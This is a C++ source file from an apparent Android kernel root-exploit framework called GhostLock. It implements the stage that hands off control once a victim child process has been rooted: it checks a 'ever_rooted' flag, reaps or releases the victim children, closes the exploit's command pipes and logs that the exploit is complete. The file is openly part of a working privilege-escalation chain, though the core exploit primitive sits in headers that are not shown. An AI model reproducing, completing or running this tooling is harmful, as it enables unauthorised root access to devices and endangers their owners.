/*
 * GhostLock — umh_forward frontend procedure.
 *
 * Terminal handoff path decoupled from KernelSU manager polling, matching the
 * responsibility split documented in route/frontend_contract.hpp.
 */

#include "session/umh_forward_frontend.hpp"

#include "attack/ops.hpp"
#include "kernelsnitch/utils.h"
#include "session/exploit_session.hpp"

#include <sys/wait.h>
#include <unistd.h>

#include <cstdint>

namespace ghostlock::session::frontend {
    StageResult UmhForwardPolicy::run(ExploitSession &session, const VictimChain &chain) {
        return run_umh_forward_handoff(session, chain);
    }

    StageResult run_umh_forward_handoff(ExploitSession &session, const VictimChain &chain) {
        const int32_t child_alive = chain.child_alive;
        const int32_t ever_rooted = chain.ever_rooted;
        victim::VictimContext &pipes = session.victim;
        const pid_t child = pipes.child();
        const pid_t parked_child = session.parked_victim;
        support::UniqueFd &parked_cmd_w = session.parked_victim_cmd;

        usleep(session::g_exploit_session.profile.handoff_pre_dispatch_settle_ms() * 1000U);
        attack::timer_mark("exploit complete");
        support::log_environment("end");
        if (!ever_rooted) {
            pr_error("w2 never rooted a child\n");
            return StageResult::Failed;
        }

        if (child_alive && child > 0) {
            pipes.cmd_write.reset();
            waitpid(child, nullptr, WNOHANG);
            (void) pipes.release_child();
        } else if (parked_child > 0) {
            parked_cmd_w.reset();
            waitpid(parked_child, nullptr, WNOHANG);
            session.parked_victim = -1;
        }
        pipes.cmd_write.reset();
        pipes.uid_read.reset();
        parked_cmd_w.reset();

        pr_success("umh_forward: handoff complete (seccomp_ok=%d)\n", chain.seccomp_ok);
        attack::timer_mark("handoff complete");
        return StageResult::Done;
    }
} // namespace ghostlock::session::frontend
